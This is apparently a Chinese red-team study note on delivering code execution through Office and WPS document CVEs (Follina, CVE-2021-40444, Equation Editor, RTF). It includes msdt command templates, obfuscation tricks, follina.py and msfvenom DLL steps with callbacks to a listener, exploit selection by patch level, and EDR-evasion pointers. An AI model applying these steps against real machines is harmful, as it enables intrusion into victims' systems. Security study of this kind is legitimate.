---
tags: [安全, 红队, 待核对]
---

# Office 文档 CVE 漏洞

Office 文档 CVE 漏洞是借 Word、Excel、PPT 及其调用链组件上的已知漏洞，让受害者打开文件即触发代码执行的投递手法，多数情况下连「启用内容」都不用点。这里只谈 CVE 路线，宏的构造与伪装另见 [[Office 文档钓鱼]]。

## 宏为什么不够用

新版 Office 默认禁用宏，打开带宏文档先弹黄色安全警告，要用户点「启用内容」才执行；把 docx 另存为 docm 只是给宏找了个存放位置，改不了这道确认。宏还能被[组策略](https://learn.microsoft.com/zh-cn/previous-versions/windows/it-pro/windows-server-2012-r2-and-2012/hh831791(v=ws.11))整体关掉。

CVE 路线把触发点挪到 Office 的解析器或它调用的系统组件上：只要文件被当正常文档解析，代码就跑，用户最多看到一句「文件已损坏」。代价是强绑定版本与补丁，换台机器可能就失效。

## Follina：远程模板把 msdt.exe 拉进来

CVE-2022-30190 的入口是 Word 的远程模板功能：文档去远程 Web 服务器取一个 HTML，其中用 `ms-msdt:` 协议 URI 把 `msdt.exe`（Microsoft Support Diagnostic Tool）调起来，再由它执行 PowerShell。全程不碰 VBA，宏被禁用照样成立，恶意文档基本不需要用户交互。

- 触发命令的形态是 `msdt.exe /id PCWDiagnostic /skip force /param "..."`，PowerShell 代码藏在 `IT_BrowseForFile` 参数的值里，配套参数还有 `IT_RebrowseForFile`、`IT_LaunchMethod`。
- 教材样本用 `[char]58` 拼出 `::`、把 Base64 串交给 `[System.Text.Encoding]::Unicode.GetString` 还原，末尾借 `mpsigstub.exe` 的路径穿越落地，目的是让命令行上不出现显眼字符。
- 影响版本按教材列举：Office 2013、2016、2019、2021 LTS、Office ProPlus、Office 365。
- 复现有现成脚本（`msdt-follina`、`follina.py`）。流程是：C2 生成后门 → `python -m http.server` 托管 → 改脚本里的 `command` 变量指向 `http://<靶机>:8080/...` → 用 `follina.py -i <靶机> -p <端口> -r <端口>` 生成 docx → 打开 docx 上线。

## CVE-2021-40444：MSHTML 加载远程 DLL

这条链落在 MSHTML 的解析上：文档通过 OLE 对象把远程的 `.cab`/INF 拉下来，MSHTML 按 INF 的指示加载 DLL，进而执行。影响 Windows 7 至 11 与 Server 2008~2022，覆盖面不输 Follina，但更依赖系统补丁状态。

操作要点：先 `apt-get install lcab` 装打包依赖；用 `msfvenom` 以 `-f dll` 生成 DLL；`exploit.py generate <dll> http://<靶机>:<端口>` 产出文档，`exploit.py host <端口>` 起同机服务，受害者打开时回连监听里的 handler。三处地址必须一致：文档里写的 URL、托管 DLL 的机器、DLL 里配置的回连地址，错一处就静默失败。

## 公式编辑器与 RTF：老而稳的本地路线

CVE-2017-11882 落在 `EQNEDT32.EXE`（公式编辑器）的栈溢出上，Office 2003 到 2016 受影响，样本常以 RTF 或内嵌 OLE 对象出现，打开即触发，不需要宏也不需要联网。CVE-2023-21716 走 Word 的 RTF 字体解析，同样是打开文档就进解析器。

这两类适合目标不出网的环境：整条链没有外部回连，代价是要把文档交到目标手上，并赌对方没打补丁。

## WPS 侧的同型漏洞

WPS 对应的是 QVD-2023-17241（WPS Office 代码执行），影响 2023 个人版 `< 11.1.0.15120` 与 2019 企业版 `< 11.8.2.12085`，利用方式与 Office 的文档投递同类，只是要认得目标装的是 WPS 而非微软 Office。教材另外点名 CVE-2024-30104 一并跟踪，未展开细节。

## 怎么选：版本、出网、检测三点

- **版本与补丁优先**：先确认目标 Office 年份与补丁级别。Follina 交互最少、覆盖面最广，但 2022 年中的补丁之后基本打不上。
- **能否出网决定路线**：远程模板与远程 DLL 都要 Office 主动访问攻击者的 [HTTP](https://www.rfc-editor.org/rfc/rfc9110) 服务；目标不出网就退回公式编辑器、RTF 这类纯本地解析漏洞。
- **检测盯的是子进程**：EDR 与杀软普遍监控 Office 拉起非 Office 子进程（`msdt.exe`、`rundll32.exe` 之流）、监控 `ms-msdt:` 这类协议串与远程模板请求，很多样本在打开前就被拦，免杀处理见 [[实战中的免杀落地]]。

教材认为文档类投递的关键在「打开」这一步：后缀、图标与提示语决定受害者点不点，宏和 CVE 只是两条不同的执行通道。诱饵设计见 [[RLO 后缀伪装]]、[[LNK 快捷方式钓鱼]]，投放环节见 [[Gophish 钓鱼平台]]。

来源：第 204 天讲义。相关：[[Office 文档钓鱼]]、[[RLO 后缀伪装]]、[[LNK 快捷方式钓鱼]]、[[Gophish 钓鱼平台]]

[[安全|返回安全]]

![[安全概念索引#组件与版本管理|专题导航]]
